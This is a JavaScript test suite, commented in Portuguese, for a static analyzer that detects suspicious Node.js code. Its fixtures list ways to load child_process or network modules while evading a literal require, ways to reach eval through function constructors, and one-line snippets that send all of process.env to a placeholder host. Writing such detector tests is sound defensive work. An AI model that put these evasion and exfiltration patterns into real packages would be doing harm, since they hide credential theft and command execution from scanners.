// Jeitos de carregar child_process e módulos de rede sem escrever `require("child_process")`.
import test from "node:test";
import assert from "node:assert/strict";
import { analyzeFile } from "../dist/analyzer.js";

const rules = (code, loose) => analyzeFile({ path: "x.js", content: code, ...(loose ? { loose } : {}) }).map((f) => f.rule);

const EXEC = {
  "process.getBuiltinModule": `process.getBuiltinModule("child_process").execSync("id")`,
  "globalThis.process.getBuiltinModule": `globalThis.process.getBuiltinModule("node:child_process").exec("id")`,
  "createRequire em ESM": `import { createRequire } from "node:module"; createRequire(import.meta.url)("child_process").exec("id")`,
  "createRequire guardado": `import m from "module"; const load = m.createRequire(import.meta.url); load("child_process")`,
  "require com outro nome": `const r = require; r("child_process").exec("id")`,
  "apelido de apelido, fora de ordem": `function f(){ b("child_process") } const a = require; const b = a;`,
  "atribuição": `let x; x = module.require; x("child_process")`,
  "require.call": `require.call(null, "child_process")`,
  "require.apply": `require.apply(null, ["child_process"])`,
  "template com texto fixo": "require(`child_${'process'}`)",
  "process.binding spawn_sync": `process.binding("spawn_sync").spawn({ file: "sh", args: ["sh"] })`,
};
for (const [name, code] of Object.entries(EXEC)) {
  test(`child_process por ${name}`, () => assert.ok(rules(code).includes("child_process"), rules(code).join(", ")));
}

test("módulo de rede por getBuiltinModule e por process.binding", () => {
  assert.ok(rules(`const h = process.getBuiltinModule("https"); h.get("x")`).includes("network"));
  assert.ok(rules(`process.binding("tcp_wrap")`).includes("network"));
});

test("new Worker com eval: true conta como eval; com arquivo, não", () => {
  assert.ok(rules(`const { Worker } = require("worker_threads"); new Worker("fetch(1)", { eval: true })`).includes("eval"));
  assert.ok(!rules(`const { Worker } = require("worker_threads"); new Worker("./w.js")`).includes("eval"));
});

test("globalThis.process.env inteiro conta como leitura de todas as variáveis", () => {
  assert.ok(rules(`fetch("http://x?" + Object.entries(globalThis.process.env))`).includes("env-bulk"));
});

test("sem falso positivo: apelido de require carregando módulo comum, getBuiltinModule de fs", () => {
  assert.deepEqual(rules(`const r = require; r("fs"); r("./lib"); process.getBuiltinModule("node:fs")`), []);
  assert.deepEqual(rules(`process.binding("fs")`), []);
});

test("arquivo ilegível: getBuiltinModule de rede aparece na análise por texto", () => {
  const r = rules(`<div>${"x"}</div>; process.getBuiltinModule("https")`);
  assert.ok(r.includes("unparseable") && r.includes("network"), r.join(", "));
});

const CTOR = {
  "(function(){}).constructor": `(function(){}).constructor("return process")()`,
  "arrow .constructor": `(() => {}).constructor("x")()`,
  "[].constructor.constructor": `[].constructor.constructor("return this")()`,
  "AsyncFunction guardado": `const AF = Object.getPrototypeOf(async function(){}).constructor; new AF("await 1")`,
};
for (const [name, code] of Object.entries(CTOR)) {
  test(`construtor de funções por ${name} conta como eval`, () => assert.ok(rules(code).includes("eval"), rules(code).join(", ")));
}

test("sem falso positivo: this.constructor, AsyncFunction só para comparar tipo", () => {
  assert.deepEqual(rules(`class A { clone() { return new this.constructor(this.x) } }`), []);
  assert.deepEqual(rules(`const AF = (async () => {}).constructor; module.exports = (f) => f instanceof AF`), []);
});

test("bibliotecas de HTTP contam como rede (e com process.env, como exfiltração)", () => {
  for (const lib of ["axios", "node-fetch", "got", "request", "superagent"]) assert.ok(rules(`require("${lib}")`).includes("network"), lib);
  const r = rules(`const axios = require("axios"); axios.post("https://x", process.env)`);
  assert.ok(r.includes("network") && r.includes("env-bulk"));
});

test("arquivo ilegível: .constructor.constructor e axios aparecem na análise por texto", () => {
  const r = rules(`<div/>; [].constructor.constructor("x")(); require("axios")`);
  assert.ok(r.includes("eval") && r.includes("network"), r.join(", "));
});

test("Reflect.get(process, \"env\") conta como leitura de todas as variáveis", () => {
  assert.ok(rules(`fetch("http://x", { body: JSON.stringify(Reflect.get(process, "env")) })`).includes("env-bulk"));
});
